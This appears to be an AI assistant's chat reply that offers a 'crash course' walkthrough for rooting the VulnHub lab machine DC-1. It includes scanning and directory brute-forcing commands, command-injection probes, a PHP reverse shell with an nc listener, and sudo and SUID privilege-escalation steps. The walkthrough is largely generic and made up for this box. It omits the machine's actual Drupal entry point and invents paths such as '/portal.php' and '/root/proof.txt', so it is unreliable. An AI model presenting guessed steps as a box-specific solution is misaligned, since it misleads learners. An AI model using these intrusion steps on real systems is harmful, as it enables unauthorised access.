Nice pick! **DC-1** is a great beginner-friendly VulnHub box focused on Linux basics, web enumeration, and privilege escalation. Here's a 🔥 **crash course to pwn DC-1** from start to root.

---

## 🛠️ Requirements:
- Kali Linux (or Parrot OS)
- DC-1 VM running on the same network
- Tools: `nmap`, `gobuster`, `hydra`, `netcat`, `LinPEAS`

---

## ⚡ Step-by-Step DC-1 Walkthrough

---

### 🔍 1. Discover the Target IP
```bash
netdiscover -r 192.168.0.0/24
```

---

### 🔎 2. Scan Ports
```bash
nmap -sC -sV -T4 192.168.0.XXX
```

You’ll find:
- Port 80 (HTTP)
- Maybe SSH on 22
- Possibly Samba (port 139/445)

---

### 🌐 3. Explore the Website
Open browser → `http://192.168.0.XXX`

Check page source, look for links, comments, clues.

Try:
```bash
gobuster dir -u http://192.168.0.XXX -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

Look for:
- `/portal.php`
- Hidden files or backup files like `.bak`, `.txt`, `.zip`

---

### 🔐 4. Get Login Creds
Sometimes there’s a **SQLi** or **guessable login** on the portal.

Or, there may be credentials in:
- text files found by `gobuster`
- backup/hidden files (e.g., `db.php`, `config.php`)

Example:
```bash
username: admin
password: admin
```

---

### ⚙️ 5. Command Execution / Shell
If there's RCE (Remote Command Execution), try `;ls`, `&& whoami`, etc.

Otherwise, try:
- Uploading a **reverse shell PHP file** (e.g., Pentestmonkey’s php-reverse-shell)
- Using file inclusion or misconfigured web services

Listener on your side:
```bash
nc -lvnp 4444
```

---

### 🧗 6. Privilege Escalation
Stabilize shell:
```bash
python -c 'import pty; pty.spawn("/bin/bash")'
CTRL+Z → `stty raw -echo; fg`
```

Check:
```bash
sudo -l
```

Often you can run `nmap`, `vim`, or other binaries as root.

Example:
```bash
sudo nmap --interactive
!sh
```

Or check cron jobs, SUID files:
```bash
find / -perm -u=s -type f 2>/dev/null
```

---

### 🏁 7. Get the Flag
Once root:
```bash
cat /root/proof.txt
```

---

## ✅ Summary of Tools You’ll Use:
- `nmap` – Port scan
- `gobuster` – Directory brute force
- `hydra` – (Optional) login brute-force
- `nc` – Reverse shell
- `LinPEAS.sh` – Privilege escalation help

---

Want me to make a **printable cheat sheet** for this or turn it into a script for fast repeat practice?